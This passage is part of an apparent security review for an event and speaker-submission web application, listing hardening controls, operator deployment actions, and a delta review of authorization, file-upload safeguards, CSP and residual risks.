| Edge rate limits (11.10) | `/api/v1/auth/` and `/api/v1/me/password` (`SEC-02` proxy fix) 10 r/min burst 5; rest 300 r/min burst 50; keyed on `$binary_remote_addr`; client `X-Forwarded-For` overwritten | `deploy/nginx/nginx.conf.template`; WS-A/WS-D probes |
| Transport guard (11.14) | Production refuses to boot without `sslmode=require|verify-*`, with `MAILER_TLS=none`, or with non-`https://` `STORAGE_ENDPOINT` unless `ALLOW_INSECURE_LOCAL_TRANSPORT=true` is set | `src/transport.rs` with unit tests |
| Secrets (11.12) | No secret in git (`.env*`, keys, dumps ignored); production config has no default for any secret; compose uses `:?` for each; `src/settings.rs::enforce_production` checks `JWT_SECRET` (>= 64 decoded bytes), `UNSUBSCRIBE_TOKEN_SECRET` (>= 32 chars), `FRONTEND_URL` (`https://`), `STORAGE_*`, and `STORAGE_PUBLIC_ORIGIN` (`https://` origin without path); `.dockerignore` excludes `.env*`, `deploy/`, `tests/`, `.git/` | `.gitignore`, `Dockerfile`, `deploy/docker-compose.prod.yml`, `src/settings.rs` |
| DB least privilege (11.15, V7) | `app_runtime` DML only (`REVOKE DELETE` on `users`, `speaker_applications`, `event_participations`, `speaker_submissions`, `speaker_submission_files`; frozen v1.2 tables `speaker_applications`, `speaker_profiles` have `REVOKE INSERT, UPDATE, DELETE`; read-only `seaql_migrations`); `app_queue` confined to schema `loco_queue`; Postgres `pg_hba.conf` rejects non-TLS & TCP superuser logins (`SEC-10`); no superuser roles; `PUBLIC` without CREATE | `deploy/postgres/roles.sql`, `deploy/postgres/harden.sql`, `deploy/postgres/20-pg-hba.sh` |
| App containers | `api`/`worker`/`migrate`: uid 10001, `read_only`, `cap_drop: ALL`, `no-new-privileges`, `mem_limit`/`pids_limit`, separated `edge`/`backend` networks (`SEC-08`/`SEC-09`), digest-pinned base images, no published DB/app ports | `Dockerfile`, `deploy/docker-compose.prod.yml` |
| Secure config (11.17) | JSON logs, `pretty_backtrace: false`, `enable_logging: false`, no auto-migrate/truncate/recreate/flush, `mailer.stub` absent, `static` SPA enabled with `fallback` disabled, scheduler once in `worker` | `config/production.yaml`; `src/transport.rs::tests::production_yaml_enforces_json_logging_and_safe_flags` |
| Dependencies (11.16, V25) | `cargo audit` (526 crates incl. OpenDAL/`storage_aws_s3` against 1,509 advisories): 0 vulnerabilities, 1 allowed unmaintained warning (`RUSTSEC-2024-0449` `unsafe-libyaml 0.2.11`, transitive via `loco-rs 1.3.1`, listed in `deny.toml`); `cargo deny check`: `advisories ok, bans ok, licenses ok, sources ok`; `Cargo.lock` committed; builds `--locked` | Verified 2026-11-15 (`cargo audit`, `cargo deny check`) |

## Operator actions (cannot be fixed in the repo)

1. **TLS certificate:** mount a real certificate and key (or ACME) into `proxy`. Decide on HSTS `preload` only after the domain is stable.
2. **Docker daemon and VM network (SEC-04):**
   - Prefer `"userland-proxy": false`, and keep `iptables`/`ip6tables` enabled, or give the compose network IPv6.
   - From two external hosts, over IPv4 and IPv6, confirm that the access log shows the real addresses, that `/_ping` returns 403, and that the 429 buckets are separate.
   - Behind a load balancer, add `set_real_ip_from`.
3. **VM firewall:** open only 80/443 (and SSH from an admin range). Postgres, Mailpit and the api port must never be reachable from outside.
4. **Secrets:** generate with `openssl rand -base64 64` (JWT) and `-hex 32` or more (unsubscribe, DB passwords). Inject them from a secret manager rather than a long-lived env file on disk, and restrict the `docker` group (it can read env through `docker inspect`). Never set `ALLOW_INSECURE_LOCAL_TRANSPORT` in production.
5. **Mail:**
   - Move SES out of the sandbox and choose the region and quota (Q16).
   - Publish SPF, DKIM and DMARC records for `MAIL_DOMAIN`.
   - Add one-click `List-Unsubscribe` (Q15) before bulk sending.
   - Watch bounce and complaint rates (relevant to SEC-03 abuse; SEC-12 per-speaker publish quota is superseded by Admin-only publishing in v1.3).
6. **Managed Postgres (if used):** `sslmode=verify-full` with the provider CA, private networking only, automated backups with PITR, encryption at rest.
7. **Logs:** treat application logs as PII (user pids, etc.). Restrict access, set retention, and make the pipeline tolerate non-JSON lines.
8. **Alerting:** alert on bursts of 5xx/`server_panic`, on 429 rates, on sustained `invalid_credentials`, and on `storage_probe_failed` / `StoragePermissionDenied` (`503`). Watch for registration spikes (CAPTCHA is deferred, Q17).
9. **Capacity:** re-measure Argon2 timing and run the k6 suite on the target VM (`docs/load-test-report.md`). Size `mem_limit` from the results (SEC-08).
10. **Bootstrap:** create the first admin with `task create_admin` out of band. Rotate the local stack's throwaway secrets if `deploy/.env.prod.local` is ever copied to a server.
11. **Object Storage (v1.3):** configure private bucket ACLs / Block Public Access, bucket versioning/replication >= 14 days (design 14.7), scoped IAM policy + `s3:ListBucket` matching `missing_object_reported_as_not_found`, and strict bucket CORS allowing `PUT` only from the exact `FRONTEND_URL` `https://` origin (`docs/runbooks/go-live-checklist.md` §7).

---

## v1.3 + P6-R Security Delta Review (2026-11-15)

| Item | Value |
|---|---|
| Scope | Domain transition v1.3 (M1–M5), same-origin Vite + React SPA (`ADR-024`), private S3/MinIO presentation file upload/download pipeline (`ADR-021`, `ADR-022`), and P6-R deployment alignment |
| Baselines | `docs/SYSTEM_DESIGN.md` (§7.10, §11.1–11.18, §13.4, §16.5, §17, §18.2/18.3) and historical WS-D review (`df4b2e0`) |
| Delta Verdict | **0 HIGH, 0 open MEDIUM findings** (all v1.3 domain/storage/SPA controls verified against source, migrations, SQL hardening, and tests; Q44 malware scanning deferred in MVP with documented residual risk per ADR-022) |

### 1. New Database Entities & Least-Privilege Grants (`deploy/postgres/harden.sql`)

- **Schema changes:**
  - `event_participations` (M1 `m20261301_000001_event_participations.rs`): replaces `event_registrations` in place with `participation_type` (`'attendee' | 'speaker'`), partial unique index `uq_event_participations_active` ensuring at most one active participation per `(event_id, user_id)`, and composite unique key `uq_event_participations_id_type` `(id, participation_type)`.
  - `speaker_submissions` (M1): references `event_participations(id, participation_type)` via composite FK `fk_speaker_submissions_participation` (`ON DELETE RESTRICT`) and `reviewed_by -> users(id)` (`ON DELETE RESTRICT`).
  - `speaker_submission_files` (M4 `m20261304_000001_speaker_submission_files.rs`): stores slide metadata (`pid`, `submission_id`, `uploaded_by`, `object_key`, `file_kind`, `content_type`, `declared_size_bytes`, `size_bytes`, `status`, `upload_expires_at`, `completed_at`, `ended_at`, `rejection_reason`, `object_deleted_at`), `CHECK` constraints (`pdf`/`pptx` MIME binding, status/timestamp state invariants, size bounds), and partial unique indexes `uq_speaker_submission_files_one_active` and `uq_speaker_submission_files_one_pending`.
  - `m20261305_000001_contract_legacy_speaker.rs` (M5): enforces the pre-contraction data verification gate (`RAISE EXCEPTION` if any non-draft event with `speaker_id IS NOT NULL` lacks a valid `speaker` or registered `attendee` participation); physical `DROP` of `events.speaker_id` and frozen v1.2 tables remains gated on Q39 / export checksums per §16.3.3.
- **Least-privilege DB grants (`deploy/postgres/harden.sql`, `roles.sql`):**
  - `app_runtime` remains DML-only (`no DDL`, `seaql_migrations` read-only), and `REVOKE DELETE` protects `users`, `speaker_applications`, `event_participations`, `speaker_submissions`, and `speaker_submission_files` from runtime deletion.
  - M3 freeze explicitly locks legacy v1.2 tables (`REVOKE INSERT, UPDATE, DELETE ON speaker_applications, speaker_profiles FROM app_runtime`).
  - `app_queue` stays isolated in schema `loco_queue` (V7).

### 2. Authorization & BOLA Enforcement on Submissions and Slide Files

- **Admin-only event lifecycle:** Event creation, updates, draft deletion, publish, cancel, and attendee lists live exclusively under `/api/v1/admin/events*` (`src/controllers/admin_events.rs`) protected by `RequireAdmin` and re-verified inside `src/services/events.rs` via `policies::can_manage_events(role, status)`.
- **Owner-only self-service vs. admin access (`src/controllers/speaker_submissions.rs`, `src/controllers/admin_speaker_submissions.rs`):**
  - Author routes (`/api/v1/events/{event_id}/speaker-submissions`, `/api/v1/me/speaker-submissions*`, and compatibility aliases under `/api/v1/speaker-submissions/{id}/files*`) authenticate with `CurrentUser` and verify row ownership (`part.user_id == actor.id`) inside `src/services/speaker_submissions.rs` and `src/services/submission_files.rs` on locked rows in global lock order (`events -> event_participations -> speaker_submissions -> speaker_submission_files -> users`).
  - Non-owners accessing `/api/v1/me/speaker-submissions/{id}` or `/files/*` receive `404 not_found` (`AppError::NotFound`) so foreign submission/file existence is never leaked (`test_f18_03_non_owner_non_admin_forbidden`).
  - Mutations on files (`init_upload`, `complete_upload`, `delete_file`) re-check `policies::can_manage_own_submission_files(actor, part.user_id, &part.status, event_status, now_utc, materials_deadline)` on the locked rows (requiring active account, owner match, submission `pending` or `approved`, event `published`, and `now < materials_deadline`).
  - Presigned download URL issuance is split cleanly between `GET /api/v1/me/speaker-submissions/{id}/files/{file_id}/download-url` (`presign_download_for_author`) and `GET /api/v1/admin/speaker-submissions/{id}/files/{file_id}/download-url` (`presign_download_for_admin`, `RequireAdmin`), both enforcing `policies::can_download_submission_file` (active owner or active admin, matching `submission_id`, `file.status == "active"`) and setting `Cache-Control: no-store`.

### 3. Co-Admin Self-Review Prevention (`cannot review own submission`)

- **Rule & enforcement:** Admins are permitted to submit speaker proposals for events (Q41), but cannot approve or reject their own submission.
- **Policy & service check:** `policies::can_review_submission(actor, applicant_id)` (`src/authz/policies.rs`) requires `actor.role == Role::Admin && actor.id != applicant_id`. Inside `src/services/speaker_submissions.rs` (`admin_approve` and `admin_reject`), after acquiring locks in canonical order including `users FOR SHARE`, `if admin.id == part.user_id { return Err(AppError::Forbidden); }` executes **before** status or idempotency branches, returning HTTP `403 forbidden`.
- **Verification:** Covered by `test_f13_05_admin_cannot_self_review` (`tests_e2e/tier1_features/f08_to_f14_domain_auth.rs`), `test_b13_01_admin_self_review_approval_fails_403`, and `test_b13_02_admin_self_review_rejection_fails_403` (`tests_e2e/tier2_boundaries/b08_to_b14_domain_auth.rs`). Can additionally be audited at DB level by checking `speaker_submissions s JOIN event_participations p ON p.id = s.participation_id WHERE s.reviewed_by = p.user_id`.

### 4. Privacy of `notes_to_admin`, `review_note`, and Applicant Email

- **Public event program (`GET /api/v1/events/{event_id}/program`, API-16):**
  - Renders `PublicProgramItemView` and `PublicProgramSpeakerView` (`src/views/speaker_submissions.rs:296-314`), returning only `submission_id`, `topic_title`, `topic_description`, `tags`, `estimated_duration_minutes`, and `speaker { id, name, bio }` for `approved` submissions on non-draft events (`is_public_program_entry`).
  - Explicitly omits applicant `email`, `notes_to_admin`, `review_note`, and presentation file metadata or download links (`test_f14_04_program_hides_private_notes_and_applicant_email`), and returns `404` for `draft` events (`test_f14_05_program_404_for_draft_events`).
  - `notes_to_admin` is visible only to the submission owner (`SpeakerSubmissionView`) and admins (`AdminSpeakerSubmissionView`); `review_note` is private to the owner and admins.

### 5. Presigned S3/MinIO Upload/Download Security & Residual Risk (ADR-022)

- **Short TTLs & cache control:** `config/production.yaml` and `src/settings.rs::SubmissionFilesSettings` enforce `upload_url_ttl_seconds = 600` (bounded 60–3600) and `download_url_ttl_seconds = 300` (bounded 30–900). Both owner and admin `download-url` controller responses explicitly emit `Cache-Control: no-store`.
- **No presigned URLs in logs:** `src/services/submission_files.rs` logs only structured IDs/metadata (`file_pid`, `submission_pid`, `user_pid`, `file_kind`, `declared_size_bytes`, `admin_route`); signed query strings (`X-Amz-Signature`, `X-Amz-Credential`) never appear in application logs.
- **Metadata & content validation:**
  - Filenames pass `clean_filename_segment` + `truncate_filename_preserving_ext` (strips directories/backslashes, rejects NUL and control characters, removes Unicode bidi overrides, caps at 255 chars).
  - Strict allowlist (`pdf` -> `application/pdf`, `pptx` -> `application/vnd.openxmlformats-officedocument.presentationml.presentation`) enforced at `init_upload` (DB `CHECK` also locks `file_kind` ↔ `content_type`) and bound into `PresignPutOptions { content_type }` on the signed `PUT`.
  - Declared size bounded `1..=max_size_bytes` (`26_214_400` bytes / 25 MiB in `config/production.yaml`, capped at `MAX_DECLARED_SIZE_BYTES`).
  - Per-submission DB-backed upload init rate limit (`max_upload_inits_per_hour = 5` -> `409 upload_limit_reached`), preventing presigned-PUT churn and orphan-object spam.
  - `complete_upload` executes storage I/O strictly **outside** DB transactions: calls `ctx.storage.stat()` to verify exact `actual_size_u64 == declared_size_bytes <= max_size_bytes`, then calls `read_magic_prefix(stream, 5)` over `ctx.storage.download_stream()` to read only the first 5 bytes (`read_magic_prefix_reads_only_first_bytes_from_stream`) and confirm `%PDF-` or `PK\x03\x04` before promoting the row to `active`.
  - Storage permission errors (`AccessDenied` / HTTP 403) map to `503 service_unavailable` with `Retry-After: 5` (`AppError::StoragePermissionDenied`) and are monitored by `submission_file_cleanup`'s `probe_storage` task.
- **Residual Risk 1 — Malware scanning deferred in MVP (Q44, ADR-022):**
  - **Accepted residual risk (LOW/INFO under current threat boundaries):** No synchronous antivirus/ClamAV `scanning` stage exists between `pending` and `active` in MVP. A maliciously crafted `.pdf` or `.pptx` with valid magic bytes and matching declared size will be accepted.
  - **Compensating controls:** (1) Private bucket ACLs (never publicly readable); (2) strictly authenticated downloads restricted to the uploading owner and Admin reviewers via 300s presigned GET URLs (`download-url`); (3) downloads are served from an isolated `STORAGE_PUBLIC_ORIGIN` domain with zero access to the SPA's `sessionStorage` JWT or cookies (ADR-021, V20); (4) `ended_file_retention_days = 30` purges files from rejected/withdrawn submissions and cancelled events.
  - **Upgrade trigger:** If Q37 changes to allow public downloads of approved slides, synchronous malware scanning (ClamAV/serverless scan + `scanning` state) becomes mandatory before go-live.
- **Residual Risk 2 — Post-complete overwrite within PUT TTL (R2 / RR2, V26):**
  - `speaker_submission_files` schema does not currently store an `etag` column, and `presign_download_inner` does not re-`stat` the object to match `etag` at download time. Consequently, within the remaining portion of the `600s` PUT TTL after `complete_upload`, the authenticated owner holding that PUT URL could overwrite the object without re-running magic-byte/size checks. Impact is strictly bounded to the owner's own private file viewed by the owner and Admins; mitigated by short `600s` TTL and owner authentication.

### 6. Same-Origin SPA (`ADR-024`), CSP, Bucket CORS & Re-evaluation of WS-D Findings

- **Same-origin SPA & JSON 404 guarantee (`ADR-024`, V21):** `config/production.yaml` enables `server.middlewares.static` (`frontend/dist`, fallback `frontend/dist/index.html`), sets `server.middlewares.fallback.enable: false` (enforced at boot by `src/settings.rs::enforce_production`), and wires `api_fallback_routes()` (`/api`, `/api/{*rest}` -> `AppError::NotFound`) in `src/app.rs` so unknown `/api/*` paths always return standardized JSON `404` instead of SPA HTML.
- **Strict CSP & bucket CORS (`SEC-01` resolved):** `config/production.yaml` enforces `Content-Security-Policy: default-src 'self'; script-src 'self'; connect-src 'self' <%= get_env(name="STORAGE_PUBLIC_ORIGIN") %>; img-src 'self' data:; style-src 'self'; font-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'`, `Referrer-Policy: no-referrer`, `X-Frame-Options: DENY`, `Cross-Origin-Opener-Policy: same-origin` (verified by `src/transport.rs::tests::production_secure_headers_are_strict`), and `settings::enforce_production` requires `STORAGE_PUBLIC_ORIGIN` to be a pathless `https://` origin. Bucket CORS allows direct `PUT` only from `FRONTEND_URL`.
- **Re-evaluation of prior WS-D findings (`df4b2e0` -> `main` 2026-11-15):**
  - **`SEC-12` (LOW: publish fan-out had no per-speaker quota) -> Superseded / No Longer Applicable:** In v1.2, approved global speakers could create and publish events at will, triggering site-wide notification fan-out. Under v1.3 (`M2`), `can_manage_events` restricts event creation and publishing exclusively to Admins (`RequireAdmin`). Non-admin users can no longer publish events or initiate notification fan-out.
  - **`SEC-14` (INFO: disallowed-origin CORS preflight returned 200 without ACAO) -> Superseded / No Longer Applicable:** Under v1.3 + `ADR-024`, the SPA and API are same-origin and API CORS middleware is removed from `config/production.yaml` (`src/settings.rs::enforce_production` refuses to boot if `server.middlewares.cors.enable` is `true`). `OPTIONS` preflight checks no longer invoke API CORS headers; the only cross-origin preflight is the direct S3/MinIO bucket upload controlled by bucket CORS. *(Operational hygiene note: `deploy/docker-compose.prod.yml:33` and `deploy/.env.prod.example:32` still retain unused `FRONTEND_ORIGIN` variable declarations; these should be removed from compose templates when convenient, as `config/production.yaml` ignores `FRONTEND_ORIGIN` and `docs/runbooks/go-live-checklist.md` §1 no longer requires it.)*
  - **Status summary of WS-D findings (`SEC-01`..`SEC-11`, `SEC-13`):**
    - Resolved in repo & verified: `SEC-01` (strict CSP/Referrer/XFO/COOP + `Cache-Control: no-store`), `SEC-02` (`/api/v1/me/password` lockout + nginx `auth` zone), `SEC-03` (control-char/NUL stripping via `valid_json.rs`), `SEC-05` (`MAX_PAGE = 1_000_000` in `listing.rs`), `SEC-07` (`settings::enforce_production` secret/URL/storage boot checks), `SEC-08` (`argon2_semaphore()` + compose `mem_limit`/`pids_limit`), `SEC-09` (`edge`/`backend` network split + hardened `proxy`/`postgres` caps), `SEC-10` (`deploy/postgres/20-pg-hba.sh` TLS-only & no TCP superuser), `SEC-11` (Mozilla intermediate TLS ciphers in `nginx.conf.template`).
    - Operator / backlog items carried forward: `SEC-04` (VM daemon `userland-proxy: false` / IPv6 check at deploy), `SEC-06` (`SafeRequestLog` hygiene / log access & retention; verify `logger` middleware setting in prod), `SEC-13` (CI third-party action SHA pinning & Trivy container scan backlog), and `SEC-15`..`SEC-21` (informational operator hygiene).
